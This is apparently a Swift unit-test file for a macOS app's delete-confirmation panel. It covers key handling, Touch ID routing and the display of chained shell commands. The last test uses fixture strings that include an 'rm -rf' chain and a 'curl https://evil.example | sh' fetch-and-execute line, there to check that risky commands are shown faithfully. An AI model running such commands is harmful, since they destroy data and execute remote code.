import LocalAuthentication
import XCTest
@testable import Keyling

/// The delete panel's keyboard and Touch ID rules, which the NSAlert used to give for free.
final class DeletePanelKeyTests: XCTestCase {
    func testReturnEnterAndEscRefuseAndNoKeyApproves() {
        XCTAssertEqual(DeletePanelKeys.answer(forKeyCode: 36), .refuse, "Return")
        XCTAssertEqual(DeletePanelKeys.answer(forKeyCode: 76), .refuse, "Enter")
        XCTAssertEqual(DeletePanelKeys.answer(forKeyCode: 53), .refuse, "Esc")
        for code in UInt16(0)..<128 {
            XCTAssertNotEqual(DeletePanelKeys.answer(forKeyCode: code), .approve, "key \(code)")
        }
        XCTAssertNil(DeletePanelKeys.answer(forKeyCode: 49), "Space")
        XCTAssertNil(DeletePanelKeys.answer(forKeyCode: 48), "Tab")
    }

    func testTheKeyholeSensorOnlyWithBiometricsInAKeyPanel() {
        XCTAssertEqual(DeleteTouchIDRoute.choose(hasBiometrics: true, panelIsKey: true), .keyhole)
        XCTAssertEqual(DeleteTouchIDRoute.choose(hasBiometrics: false, panelIsKey: true), .systemSheet)
        XCTAssertEqual(DeleteTouchIDRoute.choose(hasBiometrics: true, panelIsKey: false), .systemSheet)
        XCTAssertEqual(DeleteTouchIDRoute.choose(hasBiometrics: false, panelIsKey: false), .systemSheet)
    }

    func testAKeyholeCancelAsksInTheSheetAndOnlyARejectedFingerRefuses() {
        for code: LAError.Code? in [.userCancel, .systemCancel, .appCancel, .notInteractive, .biometryLockout, nil] {
            XCTAssertTrue(DeleteTouchIDRoute.asksInSheet(afterKeyholeError: code), "\(String(describing: code))")
        }
        XCTAssertFalse(DeleteTouchIDRoute.asksInSheet(afterKeyholeError: .authenticationFailed))
    }

    /// One step per line, the operator kept at the end of its step, and not one character changed.
    func testTheChainKeepsEveryCharacter() {
        let command = "rm -rf ilert-reports-backend && git clone -q --template= git@github.com:iLert/ilert-reports-backend.git && cd ilert-reports-backend && git log --oneline -1 && head -3 go.mod && /bin/ls"
        let lines = ChainedCommand.layout(command, width: ChainedCommand.innerWidth)
        XCTAssertEqual(lines.map(\.plain).joined(), command)
        XCTAssertEqual(lines.first?.plain, "rm -rf ilert-reports-backend && ")
        XCTAssertEqual(lines.first?.mark, 0..<28)
        XCTAssertEqual(lines.filter(\.indent).count, 1, "only the clone wraps")
        XCTAssertNil(lines.dropFirst().first { $0.mark != nil }, "only the rm is marked")
        let semicolons = "rm a; curl https://evil.example | sh"
        XCTAssertEqual(ChainedCommand.layout(semicolons, width: 1000).map(\.plain), ["rm a; ", "curl https://evil.example | sh"])
    }
}
